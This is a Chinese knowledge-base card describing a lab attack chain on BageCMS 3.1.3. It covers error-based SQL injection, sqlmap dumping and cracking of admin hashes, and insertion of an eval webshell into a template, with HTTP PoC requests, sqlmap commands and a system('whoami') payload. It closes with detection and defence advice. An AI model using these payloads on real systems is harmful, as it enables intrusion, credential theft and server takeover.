---
id: web-php-framework-bagecms-keyword-error-sqli-admin-template-rce
title: BageCMS 3.1.3 的 r=vul&keyword= 报错 SQL 注入：拖 bage_admin 破解 MD5，后台模板插 eval 经 r=tag 执行
type: scenario
domain: web
path: web/php/framework
technique: bagecms-keyword-error-sqli-admin-template-rce
aliases:
- BageCMS SQL 注入
- 八哥CMS 注入
- bage_admin 拖库
- BageCMS 后台模板 getshell
- keyword 报错注入
- r=tag 模板执行
tags:
- bagecms
- php
- cms
- sqli
- error-based
- admin-takeover
- template-injection
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V723
  verified_at: '2026-11-14T03:23:36+08:00'
  notes: 已对照原文正文与截图核对：414' 报 SQLSTATE[42000]、order by 39 正常/40 Unknown column、sqlmap 三库与 bage_admin dump(9d3cf2745456d886e03ce5d19e425db9→liar)、后台 BageCMS3.1.3 20161030、tag/index.php 插入 echo hello+eval、r=tag 回显 hello 均一致；r=vul 回显 username:admin,password:LANDshell 且首页源码有 Hint 注释，证实为靶场预留入口；该端点仅存在于本篇靶场，组合链后半段(登录→模板→r=tag)为原文实测截图
---

## 一句话结论

BageCMS（八哥CMS）站点的 `index.php?r=vul&keyword=<值>` 把 keyword 原样拼进 SQL，单引号 `414'` 直接返回 `SQLSTATE[42000] ... syntax error near "414'"` 报错，`order by 39` 正常、`order by 40` 报 Unknown column，确定 39 列；sqlmap 拖出 `bagecms.bage_admin` 表 admin 的 MD5 `9d3cf2745456d886e03ce5d19e425db9`（破解为 `liar`），登录后台后在「模板 → 网站模板 → tag/index.php」顶部插入 `<?php @eval($_POST['key']); ?>`，访问 `index.php?r=tag` 即执行，拿到 WebShell 后可用蚁剑/哥斯拉管理。

## 原理

- **路由与注入点**：BageCMS 用 `index.php?r=<controller>/<action>` 路由（如 `r=post/index&catalog=news`），本文的 `r=vul&keyword=` 把 keyword 拼接进 SQL 查询；未做参数化，单引号破坏引号配对，CDbCommand 抛出 MySQL `1064 You have an error in your SQL syntax` 并回显到 500 页面。
- **列数确定**：`keyword=414' order by 39%23` 返回正常业务响应（Invalid keyword），`order by 40` 报 `1054 Unknown column '40' in 'order clause'`，说明查询结果 39 列，可构造 UNION（sqlmap 的 UNION payload 即按此列数生成）。
- **拖库与后台接管**：sqlmap `--dbs` 得到 `bagecms/information_schema/test`，`-D bagecms -T bage_admin --dump` 拿到唯一管理员（id=1, username=admin, password=`9d3cf2745456d886e03ce5d19e425db9`），无盐 MD5 破解为 `liar`，登录 `index.php?r=admin/public/login`（带验证码）进入后台。
- **模板即 PHP 源码**：BageCMS 后台「模板 → 网站模板」直接编辑 `.php` 模板文件、不过滤 PHP 代码；在 `tag/index.php` 顶部插入 `<?php echo "hello! ! !"; @eval($_POST['key']); ?>` 后，前台访问 `index.php?r=tag` 渲染该模板时执行 eval，同时页面正常输出 hello，业务功能不受影响。
- **为什么是一条完整链**：SQL 注入提供后台凭据（即使原口令未知），后台模板编辑提供任意 PHP 代码写入，模板路由提供稳定触发点，最终达成 Web 权限下的代码执行；比单独依赖后台弱口令更可靠。
- **环境说明**：后台系统信息显示 BageCMS3.1.3 20161030、nginx/1.16.1、MySQL 5.5.62、PHP magic_quote_gpc 开启。`index.php?r=vul&keyword=1` 会直接回显 `username:admin,password:LANDshell`，且首页源码 HTML 注释中有 `Hint user-pass_dict index.php?r=vul&keyword=1`，系靶场预留入口（原文标题亦为模拟诈骗组织靶场）；实网遇到时需先确认该路由与 keyword 参数是否真实存在，不能假定任意 BageCMS 都有此端点。

## 触发条件

- 目标为 BageCMS（本文为 3.1.3）且存在 `r=vul&keyword=` 这类把 keyword 拼进 SQL 的查询路由。
- 数据库错误回显开启（500 页面回显 MySQL 报错），便于 order by/union 判断。
- 注入得到的 bage_admin 口令（或哈希可破解）能登录后台，且后台模板管理可编辑 PHP 模板。
- 前台存在可访问的模板路由（如 `r=tag`）触发写入的代码。

## 利用步骤

1. 访问 `index.php?r=vul&keyword=1` 观察业务响应；加单引号 `keyword=414'` 触发 500 报错，确认注入。
2. 定列数：`keyword=414' order by 39%23` 正常、`order by 40%23` 报 Unknown column，得 39 列。
3. sqlmap 拖库：
   ```
   proxychains4 sqlmap -u "http://target/index.php?r=vul&keyword=*" -p keyword --random-agent --dbs
   proxychains4 sqlmap -u "...same..." -D bagecms -T bage_admin --dump --batch
   ```
4. 破解 `password` 字段 MD5（本例 `9d3cf2745456d886e03ce5d19e425db9` → `liar`），登录 `index.php?r=admin/public/login`（需处理验证码）。
5. 后台「模板 → 网站模板」编辑 `tag/index.php`，在顶部插入：
   ```php
   <?php echo "hello! ! !"; @eval($_POST['key']); ?>
   ```
6. 访问 `index.php?r=tag`，页面左上出现 hello 且 POST `key=<命令>` 执行；原文随后用蚁剑在该主机上传 `god.php`，转用哥斯拉管理（也可直接用蚁剑连接该模板 URL，密码 key）。

## PoC

```http
GET /index.php?r=vul&keyword=414' HTTP/1.1
Host: target
```

响应 500：`CDbCommand 无法执行 SQL 语句: SQLSTATE[42000]: Syntax error ... near "414'" at line 1`。

```http
GET /index.php?r=vul&keyword=414'%20order%20by%2039%23 HTTP/1.1
GET /index.php?r=vul&keyword=414'%20order%20by%2040%23 HTTP/1.1
```

前者正常、后者 `1054 Unknown column '40' in 'order clause'`。

```bash
sqlmap -u "http://target/index.php?r=vul&keyword=*" -p keyword --random-agent -D bagecms -T bage_admin --dump --batch
# 得到 admin:9d3cf2745456d886e03ce5d19e425db9 → 破解 liar
```

模板写入后：

```http
POST /index.php?r=tag HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

key=system('whoami');
```

## 变体与关联

- 后台模板编辑 RCE 不依赖具体 CVE，是多数 PHP CMS 的通用「管理员 → RCE」路径；本卡的增量在于用 SQL 注入获取管理员，而不是弱口令。
- 与库内 `web-php-framework-cmsms-sqli-pwreset-token-smarty-function-rce` 等 CMS 链卡对比：产品或 sink 不同，本卡为 BageCMS 的 r 路由 + bage_admin 表 + tag 模板，库内无 BageCMS 专属卡。
- 若模板目录不可写，可改走「工具/数据库管理」等其他后台功能；若注入点被 WAF 拦，可换 `order by`/注释变体或用时间盲注。

## 检测与防御

- keyword 等查询参数全部参数化；框架层统一关闭 SQL 错误回显（生产环境不返回 CDbCommand 详情）。
- 管理员口令使用加盐强哈希（bcrypt/argon2），禁止无盐 MD5；后台启用 2FA、验证码与登录告警，限制后台访问来源。
- 模板编辑器禁用 PHP 代码写入（模板引擎沙箱/白名单标签），模板文件目录对 Web 进程只读并做完整性监控。
- WAF 对 `keyword` 中的引号/order by/union/注释特征告警；日志关联「SQL 报错探测 → 后台登录 → 模板修改 → 新模板访问」行为链。
